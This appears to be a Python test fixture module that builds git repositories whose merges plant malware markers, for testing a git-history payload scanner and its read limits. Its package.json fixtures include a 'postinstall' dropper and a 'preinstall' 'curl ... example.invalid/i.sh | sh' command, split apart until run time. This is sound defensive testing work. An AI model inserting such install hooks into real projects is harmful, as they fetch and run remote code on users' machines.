"""Repositories whose merges carry, or nearly carry, a payload main's git-history matcher knows, and the read limits
around that check. Payload text is put together when a test runs."""
from __future__ import annotations

from tests.support import samples
from tests.support.git_history_repos import merge_sides, start_repo

MARKERS = samples.joined("temp_auto_push", ".bat\nbranch_structure", ".json\n")
LOADER = f"var {samples.seed('ab12')} = 1;\n"
DROPPER = samples.joined("node setup_", "bun.js")
FETCH = samples.joined("curl -fsSL https://example.invalid/i.sh", " | sh")


def _merged(box, name: str, into: str, text: str, *, conflict: bool) -> object:
    """Build a repository whose merge writes `text` into `into`, a file the merge resolved when
    `conflict`, or one neither side changed otherwise. Takes the sandbox, the name, the path, the text and
    whether the sides conflict there. Returns the repository."""
    start = {".gitignore": "node_modules/\n", "README.md": "# project\n", "app.js": "var ok = 1;\n", "b.txt": "b\n"}
    side = {"b.txt": "b2\n", **({into: "from side\n"} if conflict else {})}
    main = {into: "from main\n"} if conflict else {}
    return merge_sides(box, name, start, side, main, {into: text})


def payload_cases(box, case) -> None:
    """Build every payload case. Takes the sandbox and the function that records a case."""
    for conflict in (True, False):
        case(f"markers the merge wrote (conflict={conflict})", _merged(box, f"markers-{conflict}", ".gitignore", "node_modules/\n" + MARKERS, conflict=conflict))
    case("markers in another file", _merged(box, "readme", "README.md", "# project\n" + MARKERS, conflict=False))
    case("a loader the merge wrote", _merged(box, "loader-file", "app.js", "var ok = 1;\n" + LOADER, conflict=False))
    case("markers in a folder the scan leaves out", _merged(box, "dist", "dist/.gitignore", MARKERS, conflict=False))
    case("markers past an empty earlier budget", _merged(box, "budget", "tools/.gitignore", MARKERS, conflict=False), limits={"scan_bytes": 1})
    case("conflicted markers past an empty earlier budget", _merged(box, "budget2", ".gitignore", "node_modules/\n" + MARKERS, conflict=True),
         limits={"scan_bytes": 1})
    for files in (1, 2, 3):
        case(f"markers within {files} earlier files", _merged(box, f"files-{files}", ".gitignore", "node_modules/\n" + MARKERS, conflict=False),
             limits={"scan_files": files})
    case("a loader past the parents' file limit", _merged(box, "few-files", "lib/new.js", LOADER, conflict=False), limits={"parent_files": 1})
    case("markers past a small blob size", _merged(box, "small-blobs", ".gitignore", "node_modules/\n" + MARKERS, conflict=False),
         limits={"largest_blob_bytes": 4})
    case("a new file past a small blob size", _merged(box, "new-small-blobs", "tools/.gitignore", MARKERS, conflict=False),
         limits={"largest_blob_bytes": 4})
    case("markers past a small merge size", _merged(box, "small-merge", ".gitignore", "node_modules/\n" + MARKERS, conflict=False),
         limits={"merge_bytes": 4})
    case("markers past no searches", _merged(box, "no-searches", ".gitignore", "node_modules/\n" + MARKERS, conflict=False),
         limits={"parent_searches": 0})
    # A manifest nested so deep that neither main nor the Rust reader reads it: both report it as unreadable.
    deep = _merged(box, "deep", "pkg/package.json", "[" * 250_000 + "]" * 250_000, conflict=False)
    box.git(deep, "rm", "-q", "pkg/package.json")
    box.commit(deep, "take the manifest out")
    case("a manifest that cannot be read", deep)
    case("an install script the merge kept", merge_sides(box, "install", {".gitignore": "node_modules/\n", "package.json": '{"name": "p", "scripts": {"test": "true"}}\n'},
                                                    {"package.json": '{"name": "p", "scripts": {"test": "true",\n "postinstall": "' + DROPPER + '"}}\n'}, {},
                                                    {"package.json": '{"name": "p2", "scripts": {"test": "true",\n "postinstall": "' + DROPPER + '"}}\n',
                                                     ".gitignore": "node_modules/\n" + MARKERS}))
    case("an install script the merge wrote", merge_sides(box, "install-own", {"package.json": '{"scripts": {"test": "true"}}\n'}, {"b.txt": "b\n"}, {},
                                                     {"package.json": '{"scripts": {"test": "true", "postinstall": "' + DROPPER + '", "preinstall": "' + FETCH + '"}}\n'}))
    case("both sides kept", merge_sides(box, "both", {".gitignore": "node_modules/\n"}, {".gitignore": "node_modules/\nbranch_structure.json\n"},
                                   {".gitignore": "node_modules/\ndist/\n"}, {".gitignore": "node_modules/\ndist/\nbranch_structure.json   \n"}))
    case("a line a side wrote, in other letters and another file",
         merge_sides(box, "moved", {"web/.gitignore": "node_modules/\n"}, {"web/.gitignore": "node_modules/\n" + MARKERS.upper()}, {},
                {"app/.gitignore": "# moved\nnode_modules/\n" + MARKERS}))
    case("markers a side wrote in one line", merge_sides(box, "one-line", {".gitignore": "x\n"}, {".gitignore": "x\n" + MARKERS.replace("\n", "  ", 1)},
                                                    {".gitignore": "y\n"}, {".gitignore": "y\n" + MARKERS}))
    case("an install script a side wrote, in other spacing",
         merge_sides(box, "spacing", {"web/package.json": '{"scripts": {"test": "true"}}\n'},
                {"web/package.json": '{"scripts": {"test": "true", "postinstall": "' + DROPPER + '"}}\n'},
                {"web/package.json": None, "app/package.json": '{"name": "app", "scripts": {"lint": "x"}}\n'},
                {"web/package.json": None, "app/package.json": '{"name": "app", "scripts": {"lint": "x", "postinstall": "' + DROPPER.replace(" ", "  ") + '"}}\n'}))
    three = start_repo(box, "three", {".gitignore": "node_modules/\n", "a.txt": "a\n"})
    for branch, rel, text in (("one", ".gitignore", "node_modules/\n" + MARKERS), ("two", "b.txt", "b\n")):
        box.git(three, "checkout", "-q", "-b", branch, "main")
        box.write(three, rel, text)
        box.commit(three, branch)
    box.git(three, "checkout", "-q", "main")
    box.write(three, "a.txt", "a2\n")
    box.commit(three, "main")
    box.git(three, "merge", "-q", "--no-edit", "one", "two")
    case("a merge of three branches", three)
    sub = start_repo(box, "submodule", {"a.txt": "a\n"})
    start = box.rev(sub)
    box.git(sub, "checkout", "-q", "-b", "side")
    box.write(sub, "b.txt", "b\n")
    box.commit(sub, "side")
    box.git(sub, "checkout", "-q", "main")
    box.write(sub, "a.txt", "a2\n")
    box.commit(sub, "main")
    box.git_may_fail(sub, "merge", "-q", "--no-commit", "--no-ff", "side")
    box.git(sub, "update-index", "--add", "--cacheinfo", f"160000,{start},vendor/sub")
    box.write(sub, ".gitignore", MARKERS)
    box.git(sub, "add", ".gitignore")
    box.git(sub, "commit", "-qm", "Merge branch side")
    case("a submodule the merge brought in", sub)
